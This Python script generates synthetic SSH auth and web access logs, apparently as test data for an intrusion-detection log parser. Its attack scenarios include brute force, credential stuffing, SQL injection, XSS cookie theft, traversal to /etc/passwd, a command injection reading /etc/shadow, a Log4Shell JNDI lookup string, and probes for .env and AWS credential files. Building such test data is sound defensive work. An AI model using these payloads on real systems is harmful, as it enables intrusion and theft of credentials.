"""Generate the synthetic sample logs in ../sample_logs.

All IPs come from the RFC 5737 documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24) plus private 10.0.0.0/8, so the data can
never point at a real host. Output is deterministic (fixed seed).
"""

from __future__ import annotations

import random
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "sample_logs"
rng = random.Random(1337)
HOST = "web01"


def syslog(ts: datetime, msg: str) -> str:
    return f"{ts:%b} {ts.day:2d} {ts:%H:%M:%S} {HOST} sshd[{rng.randint(1000, 65000)}]: {msg}"


def auth_log() -> list[str]:
    lines: list[tuple[datetime, str]] = []
    base = datetime(2026, 11, 14, 8, 0, 0)

    def add(ts, msg):
        lines.append((ts, syslog(ts, msg)))

    # Normal admin activity throughout the day (pubkey + occasional typo).
    for _ in range(25):
        ts = base + timedelta(minutes=rng.randint(0, 600))
        user = rng.choice(["alice", "bob", "deploy"])
        ip = rng.choice(["10.0.4.21", "10.0.4.35", "10.0.8.2"])
        if rng.random() < 0.1:
            add(ts, f"Failed password for {user} from {ip} port {rng.randint(40000, 60000)} ssh2")
            ts += timedelta(seconds=8)
        port = rng.randint(40000, 60000)
        add(ts, f"Accepted publickey for {user} from {ip} port {port} ssh2")
        add(ts, f"pam_unix(sshd:session): session opened for user {user} by (uid=0)")

    # 1) Classic brute force against root from 203.0.113.45 (30 attempts, ~2s apart).
    ts = base + timedelta(hours=2, minutes=13)
    for _ in range(30):
        add(ts, f"Failed password for root from 203.0.113.45 port {rng.randint(30000, 65000)} ssh2")
        ts += timedelta(seconds=rng.randint(1, 4))

    # 2) Username enumeration + spraying from 198.51.100.23.
    ts = base + timedelta(hours=3, minutes=40)
    for user in ["admin", "test", "oracle", "postgres", "ubuntu", "guest", "ftpuser", "pi"]:
        add(ts, f"Invalid user {user} from 198.51.100.23 port {rng.randint(30000, 65000)}")
        ts += timedelta(seconds=1)
        add(ts, f"Failed password for invalid user {user} from 198.51.100.23 port {rng.randint(30000, 65000)} ssh2")
        ts += timedelta(seconds=rng.randint(5, 20))

    # 3) Distributed low-and-slow attack on 'deploy' from a small botnet.
    ts = base + timedelta(hours=5)
    for ip in ["192.0.2.10", "192.0.2.77", "192.0.2.150", "192.0.2.201"]:
        for _ in range(2):
            add(ts, f"Failed password for deploy from {ip} port {rng.randint(30000, 65000)} ssh2")
            ts += timedelta(minutes=rng.randint(3, 9))

    # 4) Brute force that SUCCEEDS: 203.0.113.99 guesses bob's password.
    ts = base + timedelta(hours=7, minutes=2)
    for _ in range(9):
        add(ts, f"Failed password for bob from 203.0.113.99 port {rng.randint(30000, 65000)} ssh2")
        ts += timedelta(seconds=rng.randint(2, 6))
    add(ts, f"Accepted password for bob from 203.0.113.99 port {rng.randint(30000, 65000)} ssh2")
    add(ts, "pam_unix(sshd:session): session opened for user bob by (uid=0)")

    # Noise lines the parser must ignore.
    for _ in range(10):
        ts = base + timedelta(minutes=rng.randint(0, 600))
        add(ts, f"Connection closed by 10.0.4.21 port {rng.randint(40000, 60000)} [preauth]")

    lines.sort(key=lambda x: x[0])
    return [line for _, line in lines]


def access_log() -> list[str]:
    lines: list[tuple[datetime, str]] = []
    base = datetime(2026, 11, 14, 9, 0, 0)
    browsers = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 "
        "(KHTML, like Gecko) Version/18.1 Safari/605.1.15",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    ]

    def add(ts, ip, method, path, status, size, ua, ref="-"):
        stamp = ts.strftime("%d/%b/%Y:%H:%M:%S +0000")
        lines.append((ts, f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))

    # Normal browsing.
    pages = ["/", "/about", "/products", "/products/42", "/contact", "/static/app.js", "/static/style.css", "/blog"]
    for _ in range(150):
        ts = base + timedelta(seconds=rng.randint(0, 8 * 3600))
        ip = f"10.0.{rng.randint(1, 20)}.{rng.randint(2, 250)}"
        add(ts, ip, "GET", rng.choice(pages), 200, rng.randint(500, 40000), rng.choice(browsers))
    for _ in range(6):  # a few honest 404s and a failed login
        ts = base + timedelta(seconds=rng.randint(0, 8 * 3600))
        add(ts, "10.0.3.14", "GET", "/favicon.png", 404, 0, browsers[0])
    add(base + timedelta(hours=1), "10.0.3.14", "POST", "/login", 401, 120, browsers[0])

    # 1) SQL injection with sqlmap from 203.0.113.45, one payload returns 200.
    ts = base + timedelta(hours=1, minutes=30)
    sqli = [
        "/products?id=42%27%20OR%20%271%27%3D%271",
        "/products?id=42%20UNION%20SELECT%20username,password%20FROM%20users--",
        "/products?id=42%20AND%20SLEEP(5)",
        "/products?id=1;DROP%20TABLE%20users",
        "/search?q=x%27%20or%201=1--%20",
    ]
    for i, p in enumerate(sqli):
        add(ts, "203.0.113.45", "GET", p, 200 if i == 1 else 500, 1200, "sqlmap/1.8.11#stable (https://sqlmap.org)")
        ts += timedelta(seconds=3)

    # 2) Directory brute force with gobuster from 198.51.100.7.
    ts = base + timedelta(hours=2, minutes=5)
    words = [
        "admin",
        "backup",
        "old",
        "test",
        "dev",
        "api",
        "v1",
        "private",
        "cgi-bin",
        "uploads",
        "tmp",
        "logs",
        "db",
        "console",
        "staging",
        "secret",
        "internal",
        "debug",
    ]
    for w in words:
        add(ts, "198.51.100.7", "GET", f"/{w}/", 404, 0, "gobuster/3.6")
        ts += timedelta(milliseconds=0, seconds=1)
    add(ts, "198.51.100.7", "GET", "/.env", 200, 734, "gobuster/3.6")  # leaked secrets!
    add(ts + timedelta(seconds=1), "198.51.100.7", "GET", "/.git/config", 403, 0, "gobuster/3.6")

    # 3) XSS, traversal, command injection and Log4Shell probes from 192.0.2.66.
    ts = base + timedelta(hours=3, minutes=12)
    ua = browsers[1]
    for p in [
        "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
        "/download?file=../../../../etc/passwd",
        "/ping?host=127.0.0.1;cat%20/etc/shadow",
        "/?x=${jndi:ldap://192.0.2.66:1389/a}",
    ]:
        add(ts, "192.0.2.66", "GET", p, 400, 0, ua)
        ts += timedelta(seconds=20)

    # 4) Credential stuffing against /login from 203.0.113.200.
    ts = base + timedelta(hours=4, minutes=45)
    for _ in range(12):
        add(ts, "203.0.113.200", "POST", "/login", 401, 120, browsers[2], ref="https://shop.example.com/login")
        ts += timedelta(seconds=rng.randint(2, 8))

    # 5) WordPress / secrets scanner bot from 198.51.100.88.
    ts = base + timedelta(hours=6)
    for p in ["/wp-login.php", "/wp-config.php", "/phpmyadmin/", "/.aws/credentials", "/backup.zip"]:
        add(ts, "198.51.100.88", "GET", p, 404, 0, "Mozilla/5.0 (compatible; Nuclei - Open-source project)")
        ts += timedelta(seconds=2)

    lines.sort(key=lambda x: x[0])
    return [line for _, line in lines]


if __name__ == "__main__":
    OUT.mkdir(exist_ok=True)
    (OUT / "auth.log").write_text("\n".join(auth_log()) + "\n")
    (OUT / "access.log").write_text("\n".join(access_log()) + "\n")
    print(f"Wrote sample logs to {OUT}")
